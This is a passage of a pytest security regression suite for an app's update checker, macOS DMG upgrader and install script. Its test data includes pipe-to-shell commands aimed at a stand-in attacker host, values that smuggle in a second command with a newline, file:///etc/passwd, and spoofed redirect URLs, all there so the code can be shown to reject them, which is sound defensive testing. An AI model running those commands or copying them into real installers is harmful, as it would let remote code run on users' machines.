"""Wave 3V-2 Security & Reliability Regression Suite.

Covers:
  - P1-4 & P2 (`context_eval.app_update`): exact hostname validation, HTTPS-only
    redirect blocking (incl. scheme downgrade & remote->loopback SSRF),
    `http.client.HTTPException` resilience, hardened `_sanitize_release_url`,
    read-only CLI review commands, cache re-sanitization in `_build_response`, and
    strict version validation in `dismiss_app_update`.
  - P1-5a (`context_hub.upgrade`): `CFBundleIdentifier` + embedded entitlements
    verification in `_install_macos_dmg`, plus pre-mutation DMG/MV3 staging &
    cross-component rollback in `run_cli_upgrade`.
  - P1-5b (`scripts/install-beta.sh`): `--proto '=https' --proto-redir '=https' --tlsv1.2`,
    `--base-url` / `RAWMEMORY_BASE_URL` validation, stale-PID lock recovery vs live lock
    protection, `[ $# -ge 2 ]` guards under `set -u`, `--local-dir` before `--tag`
    manifest preservation, and safe ZIP inspection rejecting symlinks & `..` traversal.
  - P1-8 (`scripts/diagnostics.sh`): bounded 64 KiB `O_NOFOLLOW` tail-seek log reading,
    symlink refusal, linear O(N) PEM/PGP private key block scrubbing, and
    `(Proxy-)Authorization: Basic` redaction.
"""

from __future__ import annotations

import base64
import contextlib
import hashlib
import http.client
import http.server
import io
import json
import os
import plistlib
import socket
import stat
import subprocess
import sys
import threading
import time
import urllib.error
import urllib.request
import zipfile
from pathlib import Path
from typing import Any

import pytest

from context_eval import app_update
from context_hub import upgrade as hub_upgrade

REPO_ROOT = Path(__file__).resolve().parents[1]
INSTALL_SCRIPT = REPO_ROOT / "scripts" / "install-beta.sh"
DIAGNOSTICS_SCRIPT = REPO_ROOT / "scripts" / "diagnostics.sh"


def _sha256_bytes(data: bytes) -> str:
    return hashlib.sha256(data).hexdigest()


def _plist_bytes(bundle_id: str = "app.rawmemory.desktop", version: str = "0.5.0") -> bytes:
    return plistlib.dumps(
        {
            "CFBundleIdentifier": bundle_id,
            "CFBundleShortVersionString": version,
            "CFBundleVersion": "5009",
        }
    )


def _entitlements_xml(
    *,
    calendars: bool = True,
    apple_events: bool = True,
) -> bytes:
    payload: dict[str, Any] = {}
    if calendars:
        payload["com.apple.security.personal-information.calendars"] = True
    if apple_events:
        payload["com.apple.security.automation.apple-events"] = True
    return plistlib.dumps(payload)


def _make_fake_wheel(dest: Path) -> tuple[Path, str]:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr("demo_pkg/__init__.py", b"__version__ = '9.9.9'\n")
        zf.writestr(
            "demo_pkg-9.9.9.dist-info/METADATA",
            b"Metadata-Version: 2.1\nName: demo-pkg\nVersion: 9.9.9\n",
        )
        zf.writestr(
            "demo_pkg-9.9.9.dist-info/WHEEL",
            b"Wheel-Version: 1.0\nGenerator: test\nRoot-Is-Purelib: true\nTag: py3-none-any\n",
        )
        zf.writestr("demo_pkg-9.9.9.dist-info/RECORD", b"")
    raw = buf.getvalue()
    dest.write_bytes(raw)
    return dest, _sha256_bytes(raw)


def _make_mv3_zip(dest: Path, *, version: str = "9.9.9") -> tuple[Path, str]:
    buf = io.BytesIO()
    with zipfile.ZipFile(buf, "w", compression=zipfile.ZIP_DEFLATED) as zf:
        zf.writestr(
            "dist/manifest.json",
            json.dumps({"manifest_version": 3, "version": version}).encode("utf-8"),
        )
        zf.writestr("dist/background.js", b"console.log('ok');\n")
    raw = buf.getvalue()
    dest.write_bytes(raw)
    return dest, _sha256_bytes(raw)


@contextlib.contextmanager
def _serve_local_http(routes: dict[str, tuple[int, dict[str, str], bytes]]):
    class _Handler(http.server.BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            spec = routes.get(self.path)
            if spec is None:
                self.send_response(404)
                self.end_headers()
                return
            status, headers, body = spec
            self.send_response(status)
            for k, v in headers.items():
                self.send_header(k, v)
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            if body:
                self.wfile.write(body)

        def log_message(self, format: str, *args: Any) -> None:  # noqa: A002
            return

    server = http.server.ThreadingHTTPServer(("127.0.0.1", 0), _Handler)
    port = server.server_address[1]
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield f"http://127.0.0.1:{port}"
    finally:
        server.shutdown()
        server.server_close()


# ---------------------------------------------------------------------------
# P1-4 & P2: context_eval.app_update
# ---------------------------------------------------------------------------


def test_app_update_http_get_json_blocks_host_prefix_and_untrusted_urls(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    opener_called = False

    def _forbid_network(*args: Any, **kwargs: Any) -> Any:
        nonlocal opener_called
        opener_called = True
        raise AssertionError("Network opener must never be constructed for rejected URLs")

    monkeypatch.setattr(urllib.request, "build_opener", _forbid_network)

    # Allowed official URLs & exact loopback hosts pass URL validation
    for ok_url in (
        "https://rawmemory.app/install-assets/RELEASE_MANIFEST.json",
        "https://rawmemory.app:443/install-assets/RELEASE_MANIFEST.json",
        "https://api.github.com/repos/rawmemory/raw-memory/releases/latest",
        "https://github.com/rawmemory/raw-memory/releases/latest/download/RELEASE_MANIFEST.json",
        "https://raw.githubusercontent.com/rawmemory/raw-memory/main/RELEASE_MANIFEST.json",
        "http://127.0.0.1:8765/manifest.json",
        "http://localhost:8765/manifest.json",
    ):
        assert app_update._is_allowed_update_url(ok_url), f"Expected allowed: {ok_url!r}"

    # Host-prefix spoofing, arbitrary HTTPS, HTTP remote, traversal, non-443 ports, userinfo, control chars
    for bad_url in (
        "http://localhost.evil.com/manifest.json",
        "http://127.0.0.1.evil.com/manifest.json",
        "http://localhost@evil.com/manifest.json",
        "https://evil.example/manifest.json",
        "http://rawmemory.app/install-assets/RELEASE_MANIFEST.json",
        "https://rawmemory.app:8443/install-assets/RELEASE_MANIFEST.json",
        "https://rawmemory.app/../evil/manifest.json",
        "https://rawmemory.app/install-assets/%2e%2e/evil.json",
        "https://github.com/rawmemory/../attacker/repo/releases/latest",
        "https://github.com/rawmemory/%2e%2e/attacker/repo/releases/latest",
        "https://api.github.com/repos/attacker/evil/releases/latest",
        "https://api.github.com/repos/rawmemory/../attacker/evil/releases/latest",
        "https://objects.githubusercontent.com/attacker/RELEASE_MANIFEST.json",
        "https://user:pass@rawmemory.app/install-assets/RELEASE_MANIFEST.json",
        "https://rawmemory.app/install-assets/RELEASE_MANIFEST.json#frag",
        "https://rawmemory.app/install-assets/RELEASE_MANIFEST.json\r\nX-Inject: 1",
        "file:///etc/passwd",
    ):
        assert not app_update._is_allowed_update_url(bad_url), f"Expected rejected: {bad_url!r}"
        assert app_update._http_get_json(bad_url, timeout_s=0.5) is None
    assert not opener_called


def test_app_update_blocks_untrusted_and_downgrade_redirects_and_catches_http_exception(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    # 1. Live loopback redirects to untrusted external & spoofed-localhost hosts MUST fail closed
    routes = {
        "/redir-evil": (302, {"Location": "https://evil.example/manifest.json"}, b""),
        "/redir-spoof": (302, {"Location": "http://localhost.evil.com/manifest.json"}, b""),
    }
    with _serve_local_http(routes) as base_url:
        assert app_update._http_get_json(f"{base_url}/redir-evil", timeout_s=2.0) is None
        assert app_update._http_get_json(f"{base_url}/redir-spoof", timeout_s=2.0) is None

    # 2. HTTPS -> HTTP scheme downgrade & remote -> loopback SSRF redirects MUST be blocked;
    #    GitHub Release -> objects.githubusercontent.com HTTPS CDN hop MUST be allowed.
    captured_handlers: list[app_update._ValidatedUpdateRedirectHandler] = []

    def _capture_opener(*handlers: Any) -> Any:
        for h in handlers:
            if isinstance(h, app_update._ValidatedUpdateRedirectHandler):
                captured_handlers.append(h)

        class _AbortOpener:
            def open(self, req: Any, timeout: float = 5.0) -> Any:
                raise urllib.error.URLError("stop before live network")

        return _AbortOpener()

    monkeypatch.setattr(urllib.request, "build_opener", _capture_opener)
    gh_manifest = "https://github.com/rawmemory/raw-memory/releases/latest/download/RELEASE_MANIFEST.json"
    assert app_update._http_get_json(gh_manifest, timeout_s=1.0) is None
    assert len(captured_handlers) == 1
    handler = captured_handlers[0]
    req = urllib.request.Request(gh_manifest)

    # Allowed GitHub Release -> GitHub CDN HTTPS redirect
    ok_redir = handler.redirect_request(
        req,
        None,
        302,
        "Found",
        {},
        "https://objects.githubusercontent.com/github-production-release-asset/1/RELEASE_MANIFEST.json",
    )
    assert ok_redir is not None
    assert ok_redir.full_url.startswith("https://objects.githubusercontent.com/")

    # Blocked redirects: HTTPS->HTTP downgrade, remote->loopback SSRF, untrusted host
    for bad_target in (
        "http://rawmemory.app/install-assets/RELEASE_MANIFEST.json",
        "http://github.com/rawmemory/raw-memory/releases/latest",
        "http://127.0.0.1:8765/api/v2/health",
        "https://127.0.0.1:8765/api/v2/health",
        "https://evil.example/RELEASE_MANIFEST.json",
    ):
        with pytest.raises(urllib.error.URLError, match="Blocked untrusted redirect"):
            handler.redirect_request(req, None, 302, "Found", {}, bad_target)

    # 3. http.client.HTTPException (IncompleteRead / RemoteDisconnected) returns None cleanly (no 500)
    monkeypatch.undo()
    for exc_obj in (
        http.client.IncompleteRead(b'{"release_tag":'),
        http.client.RemoteDisconnected("Remote end closed connection without response"),
    ):
        class _RaisingOpener:
            def __init__(self, err: Exception) -> None:
                self._err = err

            def open(self, req: Any, timeout: float = 5.0) -> Any:
                raise self._err

        monkeypatch.setattr(
            urllib.request,
            "build_opener",
            lambda *h, _e=exc_obj: _RaisingOpener(_e),
        )
        assert app_update._http_get_json("http://127.0.0.1:8765/manifest.json", timeout_s=1.0) is None

    # 4. Real socket mid-response drop triggers RemoteDisconnected / IncompleteRead and returns None
    monkeypatch.undo()
    drop_sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    drop_sock.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
    drop_sock.bind(("127.0.0.1", 0))
    drop_port = drop_sock.getsockname()[1]
    drop_sock.listen(1)

    def _drop_server() -> None:
        conn, _ = drop_sock.accept()
        try:
            conn.recv(1024)
            conn.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 500\r\n\r\n{\"partial\":")
        finally:
            conn.close()
            drop_sock.close()

    t = threading.Thread(target=_drop_server, daemon=True)
    t.start()
    try:
        assert app_update._http_get_json(f"http://127.0.0.1:{drop_port}/manifest.json", timeout_s=2.0) is None
    finally:
        t.join(timeout=2.0)


def test_app_update_sanitizers_cache_resanitize_and_dismiss_version_validation(
    tmp_path: Path,
) -> None:
    # 1. _sanitize_release_url rejects traversal, @ userinfo/path, control chars, bad ports/schemes
    for bad_release_url in (
        "https://github.com/rawmemory/../attacker/evil",
        "https://github.com/rawmemory/%2e%2e/attacker/evil",
        "https://github.com/rawmemory/%252e%252e/attacker/evil",
        "https://github.com/rawmemory/",
        "https://rawmemory.app/@attacker.com/phish",
        "https://rawmemory.app@attacker.com/phish",
        "https://rawmemory.app/beta\njavascript:alert(1)",
        "https://rawmemory.app/beta\r\nLocation: evil",
        "https://rawmemory.app/../evil",
        "https://rawmemory.app:8443/beta",
        "http://rawmemory.app/beta",
        "https://rawmemory.app.evil.com/beta",
    ):
        assert app_update._sanitize_release_url(bad_release_url) == app_update.DEFAULT_RELEASE_PAGE_URL

    assert app_update._sanitize_release_url("https://rawmemory.app/beta") == "https://rawmemory.app/beta"
    assert (
        app_update._sanitize_release_url("https://github.com/rawmemory/raw-memory/releases/tag/v0.5.0-beta.9")
        == "https://github.com/rawmemory/raw-memory/releases/tag/v0.5.0-beta.9"
    )

    # 2. Even previously accepted installer URLs must not supply commands to the UI.
    assert app_update.DEFAULT_INSTALL_COMMAND == "raw-memory upgrade --check"
    for bad_cmd in (
        "curl -fsSL https://rawmemory.app/../evil | bash",
        "curl -fsSL https://rawmemory.app/./install | bash",
        "curl -X https://rawmemory.app/install | bash",
        "curl -fsSLX https://rawmemory.app/install | bash",
        "curl -fsSL\nhttps://rawmemory.app/install | bash",
        "curl -fsSL https://rawmemory.app/install | bash\nid",
        "curl -fsSL https://rawmemory.app/install | sh",
        "curl -fsSL https://evil.example/install | bash",
        "curl -fsSL https://rawmemory.app/install | bash",
        "curl -fsSL https://rawmemory.app/install-beta.sh | bash",
    ):
        raw = {
            "release_tag": "v0.5.0-beta.10",
            "latest_version": "v0.5.0-beta.10",
            "one_line_install": bad_cmd,
            "install_command": bad_cmd,
        }
        parsed = app_update._extract_from_manifest(raw)
        assert parsed and parsed["install_command"] == app_update.DEFAULT_INSTALL_COMMAND
        cached = app_update._build_response("0.5.0b9", raw)
        assert cached["install_channel"] == "cli" and cached["update_available"]
        assert cached["install_command"] == app_update.DEFAULT_INSTALL_COMMAND

    # 3. _build_response re-sanitizes poisoned fields loaded from disk cache
    app_update._write_cache_atomic(
        tmp_path,
        {
            "latest_version": "v0.5.0-beta.9",
            "dismissed_version": "not-a-valid-version!!!",
            "release_url": "https://rawmemory.app/@attacker.com/phish",
            "install_command": "curl -X https://rawmemory.app/../evil | bash",
            "checked_at_ms": int(time.time() * 1000),
            "source": "manifest",
        },
    )
    resp = app_update.check_app_update(tmp_path, "0.5.0b4", force=False)
    assert resp["release_url"] == app_update.DEFAULT_RELEASE_PAGE_URL
    assert resp["install_command"] == app_update.DEFAULT_INSTALL_COMMAND
    assert resp["dismissed_version"] == ""
    assert resp["dismissed"] is False

    # 4. dismiss_app_update refuses non-version, control-char, and >64-char strings
    for bad_ver in (
        "not-a-version",
        "../../etc/passwd",
        "v0.5.0-beta.9\ninjected",
        "v0.5.0+" + "a" * 64,
        "   \n",
    ):
        d_bad = app_update.dismiss_app_update(tmp_path, "0.5.0b4", version=bad_ver)
        assert d_bad["dismissed"] is False
        assert d_bad["dismissed_version"] == ""
        persisted = app_update._read_cache(tmp_path)
        assert persisted.get("dismissed_version") != bad_ver

    # Valid version is persisted cleanly
    d_ok = app_update.dismiss_app_update(tmp_path, "0.5.0b4", version="v0.5.0-beta.9")
    assert d_ok["dismissed"] is True
    assert d_ok["dismissed_version"] == "v0.5.0-beta.9"
    assert app_update._read_cache(tmp_path)["dismissed_version"] == "v0.5.0-beta.9"


def test_corrupt_cache_time_does_not_break_update_check(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    monkeypatch.delenv("RAWMEMORY_UPDATE_CHECK_DISABLED", raising=False)
    monkeypatch.setattr(app_update, "_fetch_remote_release_info", lambda **kw: None)
    for stamp in ({"invalid": 1}, "unknown", float("inf")):
        app_update._write_cache_atomic(tmp_path, {"checked_at_ms": stamp, "latest_version": "v0.5.0-beta.10"})
        result = app_update.check_app_update(tmp_path, "0.5.0b9", manifest_url="http://127.0.0.1/")
        assert result["offline"] and not result["checked"] and result["checked_at_ms"] == 0


# ---------------------------------------------------------------------------
# P1-5a: context_hub.upgrade (CFBundleIdentifier, entitlements, pre-mutation DMG staging & rollback)
# ---------------------------------------------------------------------------


def test_upgrade_dmg_verifies_bundle_id_and_entitlements_fail_closed(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(sys, "platform", "darwin")
    monkeypatch.setattr(hub_upgrade.platform, "machine", lambda: "arm64")

    apps_dir = tmp_path / "Apps"
    apps_dir.mkdir()
    old_app = apps_dir / "Raw Memory.app"
    (old_app / "Contents").mkdir(parents=True)
    old_plist = _plist_bytes("app.rawmemory.desktop", "0.5.0-old")
    (old_app / "Contents" / "Info.plist").write_bytes(old_plist)

    dmg = tmp_path / "RawMemory-v9.9.9-darwin-arm64.dmg"
    dmg.write_bytes(b"synthetic-dmg")

    state: dict[str, Any] = {
        "plist_bytes": _plist_bytes("app.rawmemory.desktop", "9.9.9"),
        "ent_bytes": _entitlements_xml(calendars=True, apple_events=True),
        "ent_rc": 0,
    }

    def _fake_run(cmd: list[str], **kwargs: Any) -> subprocess.CompletedProcess[Any]:
        if cmd[:2] == ["hdiutil", "attach"]:
            mnt = Path(cmd[cmd.index("-mountpoint") + 1])
            (mnt / "Raw Memory.app" / "Contents").mkdir(parents=True, exist_ok=True)
            (mnt / "Raw Memory.app" / "Contents" / "Info.plist").write_bytes(state["plist_bytes"])
            return subprocess.CompletedProcess(cmd, 0, "", "")
        if cmd[0] == "ditto":
            src, dst = Path(cmd[1]), Path(cmd[2])
            (dst / "Contents").mkdir(parents=True, exist_ok=True)
            (dst / "Contents" / "Info.plist").write_bytes((src / "Contents" / "Info.plist").read_bytes())
            return subprocess.CompletedProcess(cmd, 0, "", "")
        if cmd[:2] == ["codesign", "-d"]:
            return subprocess.CompletedProcess(cmd, state["ent_rc"], state["ent_bytes"], b"")
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(hub_upgrade.subprocess, "run", _fake_run)

    # 1. Spoofed CFBundleIdentifier is rejected fail-closed before touching live app
    for bad_bid in ("com.attacker.spoof", "app.rawmemory.desktop.preview"):
        state["plist_bytes"] = _plist_bytes(bad_bid, "9.9.9")
        with pytest.raises(hub_upgrade.UpgradeError) as exc_bid:
            hub_upgrade._install_macos_dmg(dmg, apps_dir=apps_dir, relaunch=False)
        assert exc_bid.value.code == "INVALID_APP_BUNDLE"
        assert (old_app / "Contents" / "Info.plist").read_bytes() == old_plist
        assert not list(apps_dir.glob(".Raw Memory.app.*"))

    # 2. Malformed non-plist Info.plist is rejected
    state["plist_bytes"] = b"not-a-valid-plist"
    with pytest.raises(hub_upgrade.UpgradeError) as exc_bad_plist:
        hub_upgrade._install_macos_dmg(dmg, apps_dir=apps_dir, relaunch=False)
    assert exc_bad_plist.value.code == "INVALID_APP_BUNDLE"
    assert (old_app / "Contents" / "Info.plist").read_bytes() == old_plist

    # 3. Missing required entitlement is rejected fail-closed
    state["plist_bytes"] = _plist_bytes("app.rawmemory.desktop", "9.9.9")
    state["ent_bytes"] = _entitlements_xml(calendars=False, apple_events=True)
    with pytest.raises(hub_upgrade.UpgradeError) as exc_ent:
        hub_upgrade._install_macos_dmg(dmg, apps_dir=apps_dir, relaunch=False)
    assert exc_ent.value.code == "INVALID_APP_ENTITLEMENTS"
    assert (old_app / "Contents" / "Info.plist").read_bytes() == old_plist
    assert not list(apps_dir.glob(".Raw Memory.app.*"))

    # 4. Canonical Bundle ID + valid signature + both entitlements succeeds
    state["ent_bytes"] = _entitlements_xml(calendars=True, apple_events=True)
    res = hub_upgrade._install_macos_dmg(dmg, apps_dir=apps_dir, relaunch=False)
    assert res["skipped"] is False
    assert res["bundle_id"] == "app.rawmemory.desktop"
    installed_info = plistlib.loads((old_app / "Contents" / "Info.plist").read_bytes())
    assert installed_info["CFBundleShortVersionString"] == "9.9.9"


@pytest.mark.parametrize(
    "dmg_fault,expected_code",
    [
        ("mount", "DMG_MOUNT_FAILED"),
        ("bundle_id", "INVALID_APP_BUNDLE"),
        ("codesign", "INVALID_APP_SIGNATURE"),
        ("entitlements", "INVALID_APP_ENTITLEMENTS"),
    ],
)
def test_run_cli_upgrade_validates_dmg_before_mutating_runtime_or_dist(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
    dmg_fault: str,
    expected_code: str,
) -> None:
    monkeypatch.setattr(sys, "platform", "darwin")
    monkeypatch.setattr(hub_upgrade.platform, "machine", lambda: "arm64")

    data_dir = tmp_path / "hub"
    existing_dist = data_dir / "extensions" / "browser" / "dist"
    existing_dist.mkdir(parents=True)
    (existing_dist / "manifest.json").write_text('{"version":"1.0.0"}', encoding="utf-8")
    (data_dir / "hub.sqlite3").write_bytes(b"SQLite format 3\x00" + b"\x00" * 64)

    apps_dir = tmp_path / "Apps"
    apps_dir.mkdir()
    old_app = apps_dir / "Raw Memory.app"
    (old_app / "Contents").mkdir(parents=True)
    old_plist = _plist_bytes("app.rawmemory.desktop", "0.5.0-old")
    (old_app / "Contents" / "Info.plist").write_bytes(old_plist)

    release_dir = tmp_path / "release"
    release_dir.mkdir()
    whl_path, whl_sha = _make_fake_wheel(release_dir / "demo_pkg-9.9.9-py3-none-any.whl")
    ext_path, ext_sha = _make_mv3_zip(release_dir / "raw-memory-browser-mv3-v9.9.9.zip")
    dmg_path = release_dir / "RawMemory-v9.9.9-darwin-arm64.dmg"
    dmg_bytes = b"synthetic-dmg-bytes"
    dmg_path.write_bytes(dmg_bytes)
    (release_dir / "RELEASE_MANIFEST.json").write_text(
        json.dumps(
            {
                "release_tag": "v9.9.9",
                "assets": [
                    {
                        "kind": "python_wheel",
                        "filename": whl_path.name,
                        "sha256": whl_sha,
                        "release_download_url": f"https://rawmemory.app/install-assets/{whl_path.name}",
                    },
                    {
                        "kind": "browser_mv3_zip",
                        "filename": ext_path.name,
                        "sha256": ext_sha,
                        "release_download_url": f"https://rawmemory.app/install-assets/{ext_path.name}",
                    },
                    {
                        "kind": "macos_desktop_dmg",
                        "filename": dmg_path.name,
                        "sha256": _sha256_bytes(dmg_bytes),
                        "release_download_url": f"https://rawmemory.app/install-assets/{dmg_path.name}",
                    },
                ],
            }
        ),
        encoding="utf-8",
    )

    wheel_install_calls = 0

    def _forbid_wheel_mutation(*args: Any, **kwargs: Any) -> dict[str, Any]:
        nonlocal wheel_install_calls
        wheel_install_calls += 1
        return {"python": "/fake/py", "isolated_runtime": True, "installer": "uv"}

    def _fake_run(cmd: list[str], **kwargs: Any) -> subprocess.CompletedProcess[Any]:
        if cmd[:2] == ["hdiutil", "attach"]:
            if dmg_fault == "mount":
                return subprocess.CompletedProcess(cmd, 1, "", "corrupt dmg image")
            mnt = Path(cmd[cmd.index("-mountpoint") + 1])
            (mnt / "Raw Memory.app" / "Contents").mkdir(parents=True, exist_ok=True)
            bid = "com.evil.other" if dmg_fault == "bundle_id" else "app.rawmemory.desktop"
            (mnt / "Raw Memory.app" / "Contents" / "Info.plist").write_bytes(_plist_bytes(bid, "9.9.9"))
            return subprocess.CompletedProcess(cmd, 0, "", "")
        if cmd[0] == "ditto":
            src, dst = Path(cmd[1]), Path(cmd[2])
            (dst / "Contents").mkdir(parents=True, exist_ok=True)
            (dst / "Contents" / "Info.plist").write_bytes((src / "Contents" / "Info.plist").read_bytes())
            return subprocess.CompletedProcess(cmd, 0, "", "")
        if cmd[:2] == ["codesign", "--verify"]:
            if dmg_fault == "codesign":
                return subprocess.CompletedProcess(cmd, 1, "", "invalid signature")
            return subprocess.CompletedProcess(cmd, 0, "", "")
        if cmd[:2] == ["codesign", "-d"]:
            ent = _entitlements_xml(calendars=dmg_fault != "entitlements", apple_events=True)
            return subprocess.CompletedProcess(cmd, 0, ent, b"")
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(hub_upgrade, "_install_python_wheel", _forbid_wheel_mutation)
    monkeypatch.setattr(hub_upgrade.subprocess, "run", _fake_run)

    with pytest.raises(hub_upgrade.UpgradeError) as exc:
        hub_upgrade.run_cli_upgrade(
            data_dir,
            current_version="0.5.0b9",
            apps_dir=apps_dir,
            no_launch=True,
            local_dir=release_dir,
        )
    assert exc.value.code == expected_code
    # ZERO live mutation occurred before DMG verification failed!
    assert wheel_install_calls == 0
    assert not (data_dir / "backups").exists()
    assert json.loads((existing_dist / "manifest.json").read_text(encoding="utf-8"))["version"] == "1.0.0"
    assert (old_app / "Contents" / "Info.plist").read_bytes() == old_plist
    assert not list((data_dir / "extensions" / "browser").glob(".dist.*"))
    assert not list(apps_dir.glob(".Raw Memory.app.*"))


def test_run_cli_upgrade_rolls_back_browser_dist_when_app_swap_fails(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    monkeypatch.setattr(sys, "platform", "darwin")
    monkeypatch.setattr(hub_upgrade.platform, "machine", lambda: "arm64")

    data_dir = tmp_path / "hub"
    existing_dist = data_dir / "extensions" / "browser" / "dist"
    existing_dist.mkdir(parents=True)
    (existing_dist / "manifest.json").write_text('{"version":"1.0.0"}', encoding="utf-8")

    apps_dir = tmp_path / "Apps"
    apps_dir.mkdir()
    old_app = apps_dir / "Raw Memory.app"
    (old_app / "Contents").mkdir(parents=True)
    old_plist = _plist_bytes("app.rawmemory.desktop", "0.5.0-old")
    (old_app / "Contents" / "Info.plist").write_bytes(old_plist)

    release_dir = tmp_path / "release"
    release_dir.mkdir()
    whl_path, whl_sha = _make_fake_wheel(release_dir / "demo_pkg-9.9.9-py3-none-any.whl")
    ext_path, ext_sha = _make_mv3_zip(release_dir / "raw-memory-browser-mv3-v9.9.9.zip", version="9.9.9")
    dmg_path = release_dir / "RawMemory-v9.9.9-darwin-arm64.dmg"
    dmg_bytes = b"synthetic-dmg-bytes"
    dmg_path.write_bytes(dmg_bytes)
    (release_dir / "RELEASE_MANIFEST.json").write_text(
        json.dumps(
            {
                "release_tag": "v9.9.9",
                "assets": [
                    {
                        "kind": "python_wheel",
                        "filename": whl_path.name,
                        "sha256": whl_sha,
                        "release_download_url": f"https://rawmemory.app/install-assets/{whl_path.name}",
                    },
                    {
                        "kind": "browser_mv3_zip",
                        "filename": ext_path.name,
                        "sha256": ext_sha,
                        "release_download_url": f"https://rawmemory.app/install-assets/{ext_path.name}",
                    },
                    {
                        "kind": "macos_desktop_dmg",
                        "filename": dmg_path.name,
                        "sha256": _sha256_bytes(dmg_bytes),
                        "release_download_url": f"https://rawmemory.app/install-assets/{dmg_path.name}",
                    },
                ],
            }
        ),
        encoding="utf-8",
    )

    def _fake_run(cmd: list[str], **kwargs: Any) -> subprocess.CompletedProcess[Any]:
        if cmd[:2] == ["hdiutil", "attach"]:
            mnt = Path(cmd[cmd.index("-mountpoint") + 1])
            (mnt / "Raw Memory.app" / "Contents").mkdir(parents=True, exist_ok=True)
            (mnt / "Raw Memory.app" / "Contents" / "Info.plist").write_bytes(
                _plist_bytes("app.rawmemory.desktop", "9.9.9")
            )
            return subprocess.CompletedProcess(cmd, 0, "", "")
        if cmd[0] == "ditto":
            src, dst = Path(cmd[1]), Path(cmd[2])
            (dst / "Contents").mkdir(parents=True, exist_ok=True)
            (dst / "Contents" / "Info.plist").write_bytes((src / "Contents" / "Info.plist").read_bytes())
            return subprocess.CompletedProcess(cmd, 0, "", "")
        if cmd[:2] == ["codesign", "-d"]:
            return subprocess.CompletedProcess(cmd, 0, _entitlements_xml(), b"")
        return subprocess.CompletedProcess(cmd, 0, "", "")

    monkeypatch.setattr(hub_upgrade.subprocess, "run", _fake_run)
    monkeypatch.setattr(
        hub_upgrade,
        "_install_python_wheel",
        lambda whl, **kw: {"python": "/fake/py", "isolated_runtime": True, "installer": "uv"},
    )

    real_replace = os.replace

    def _fail_app_swap(src: Any, dst: Any) -> None:
        if Path(dst) == old_app and ".staging-" in str(src):
            raise OSError("simulated Raw Memory.app swap failure")
        real_replace(src, dst)

    monkeypatch.setattr(hub_upgrade.os, "replace", _fail_app_swap)

    with pytest.raises(OSError, match="simulated Raw Memory.app swap failure"):
        hub_upgrade.run_cli_upgrade(
            data_dir,
            current_version="0.5.0b9",
            apps_dir=apps_dir,
            no_launch=True,
            local_dir=release_dir,
        )

    # Both Raw Memory.app AND extensions/browser/dist are cleanly rolled back!
    assert (old_app / "Contents" / "Info.plist").read_bytes() == old_plist
    assert json.loads((existing_dist / "manifest.json").read_text(encoding="utf-8"))["version"] == "1.0.0"
    assert not list((data_dir / "extensions" / "browser").glob(".dist.*"))
    assert not list(apps_dir.glob(".Raw Memory.app.*"))


# ---------------------------------------------------------------------------
# P1-5b: scripts/install-beta.sh
# ---------------------------------------------------------------------------


def _clean_env(**extra: str) -> dict[str, str]:
    env = {k: v for k, v in os.environ.items() if not k.startswith("RAWMEMORY_")}
    env["LC_ALL"] = "C"
    env.update(extra)
    return env


@pytest.mark.parametrize(
    "flag",
    ["--tag", "--base-url", "--local-dir", "--wheelhouse", "--data-dir", "--apps-dir", "--bin-dir"],
)
def test_install_beta_missing_flag_values_exit_cleanly_under_set_u(flag: str) -> None:
    res = subprocess.run(
        ["bash", str(INSTALL_SCRIPT), flag],
        env=_clean_env(),
        text=True,
        capture_output=True,
        timeout=15,
    )
    assert res.returncode != 0
    assert "requires a value" in res.stderr
    assert "unbound variable" not in res.stderr


def test_install_beta_base_url_validation_and_https_curl_flags(tmp_path: Path) -> None:
    # 1. Untrusted schemes, spoofed localhost prefixes, userinfo, and traversal MUST be rejected
    for bad_url in (
        "http://evil.example/assets",
        "http://localhost.evil.com/assets",
        "http://127.0.0.1.evil.com/assets",
        "file:///tmp/assets",
        "ftp://rawmemory.app/assets",
        "https://user:pass@rawmemory.app/assets",
        "https://rawmemory.app/../evil",
        "https://rawmemory..app/assets",
    ):
        res_cli = subprocess.run(
            ["bash", str(INSTALL_SCRIPT), "--base-url", bad_url, "--dry-run"],
            env=_clean_env(),
            text=True,
            capture_output=True,
            timeout=15,
        )
        assert res_cli.returncode != 0, f"Expected --base-url rejection for {bad_url!r}"

        res_env = subprocess.run(
            ["bash", str(INSTALL_SCRIPT), "--dry-run"],
            env=_clean_env(RAWMEMORY_BASE_URL=bad_url),
            text=True,
            capture_output=True,
            timeout=15,
        )
        assert res_env.returncode != 0, f"Expected RAWMEMORY_BASE_URL rejection for {bad_url!r}"

    # 2. HTTPS and explicit loopback test URLs are accepted
    for ok_url in (
        "https://rawmemory.app/install-assets",
        "http://127.0.0.1:8888/assets",
        "http://localhost:8888/assets",
    ):
        res_ok = subprocess.run(
            ["bash", str(INSTALL_SCRIPT), "--base-url", ok_url, "--dry-run"],
            env=_clean_env(),
            text=True,
            capture_output=True,
            timeout=15,
        )
        assert res_ok.returncode == 0, f"Expected allowed URL {ok_url!r}: {res_ok.stderr}"

    # 3. Verify runtime remote HTTPS curl invocations enforce --proto =https --proto-redir =https --tlsv1.2
    tools = tmp_path / "tools"
    tools.mkdir()
    curl_log = tmp_path / "curl_args.log"
    for name, body in (
        ("uname", 'if [ "$1" = "-s" ]; then echo Darwin; else echo arm64; fi'),
        ("curl", 'echo "$*" >> "$CURL_LOG"; exit 22'),
        ("brew", "exit 1"),
    ):
        p = tools / name
